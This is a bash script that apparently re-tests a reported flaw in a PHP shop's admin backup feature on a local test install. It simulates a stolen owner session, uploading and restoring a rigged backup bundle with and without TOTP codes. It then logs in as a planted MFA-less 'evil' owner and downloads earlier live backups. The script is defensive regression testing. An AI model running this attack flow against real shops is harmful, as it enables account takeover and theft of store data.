#!/bin/bash
# R73 #1 re-check (original repro adapted): stolen MFA-owner session + password, no TOTP.
# Part 1: upload and restore of an attacker bundle without a code. Part 2: the owner (with codes) uploads + restores the
# bundle; its MFA-less owner "evil" then tries to download the "before restore" snapshot (live's data).
. "$(dirname "$0")/lib.sh"
J=$W/out/victim.jar; E=$W/out/evil.jar
(cd $W/shop && php tests/e2e/reset-rate-limits.php >/dev/null)   # earlier runs used up the restore limit (3/h)
# one TOTP code per 30 s step: wait for a step after the last one used (state in a file: code() runs in a subshell)
# (a code matches its step +-1, so wait until the step is 2 past the last code the account accepted)
code() { local last=$(php $W/scripts/q.php $W/tmp/barebones-e2e-a/db/shop.sqlite "select totp_last_counter c from admin_accounts where username='r74owner'" | grep -o '[0-9]*'); last=${last:-0}
  while [ $(( $(date +%s) / 30 )) -le $((last + 1)) ]; do sleep 2; done; php $W/scripts/totp.php $W/shop $W/out/r74owner.totp; }
login $J r74owner R74-owner-password "$(code)"
T=$(csrf $J); curl -s -b $J -c $J -o /dev/null -w "1a upload w/o code: %{http_code}\n" -F "csrf_token=$T" -F current_password=R74-owner-password -F "bundle=@$W/out/evil.tar;type=application/x-tar" "$B?p=backups&action=upload"
flash $J
P1=$(rows $J | head -1 | cut -d'|' -f1)
T=$(csrf $J); curl -s -b $J -c $J -o /dev/null -w "1b restore of a listed backup w/o code: %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$P1" --data-urlencode confirm_restore=1 --data-urlencode current_password=R74-owner-password "$B?p=backups&action=restore"
flash $J
# Part 2: the legitimate owner, with codes
T=$(csrf $J); curl -s -b $J -c $J -o /dev/null -w "2a upload with code: %{http_code}\n" -F "csrf_token=$T" -F current_password=R74-owner-password -F "current_mfa=$(code)" -F "bundle=@$W/out/evil.tar;type=application/x-tar" "$B?p=backups&action=upload"
flash $J
EVIL=$(rows $J | grep -i '|Uploaded' | head -1 | cut -d'|' -f1); echo "uploaded: $EVIL"; rows $J
T=$(csrf $J); curl -s -b $J -c $J -o /dev/null -w "2b restore with code: %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$EVIL" --data-urlencode confirm_restore=1 --data-urlencode current_password=R74-owner-password --data-urlencode "current_mfa=$(code)" "$B?p=backups&action=restore"
login $E evil Evil-owner-password-1
rows $E | head -5
SNAP=$(rows $E | grep -i 'before\|restore' | head -1 | cut -d'|' -f1); echo "snapshot: $SNAP"
T=$(csrf $E); curl -s -b $E -c $E -o $W/out/stolen.tar -w "2c evil downloads the pre-restore snapshot: %{http_code} %{content_type} %{size_download} bytes\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$SNAP" --data-urlencode current_password=Evil-owner-password-1 "$B?p=backups&action=download"
flash $E
OLD=$(rows $E | grep -v -i 'before\|restore\|upload' | tail -1 | cut -d'|' -f1); echo "older backup: $OLD"
T=$(csrf $E); curl -s -b $E -c $E -o /dev/null -w "2d evil downloads an older live backup: %{http_code} %{content_type}\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$OLD" --data-urlencode current_password=Evil-owner-password-1 "$B?p=backups&action=download"
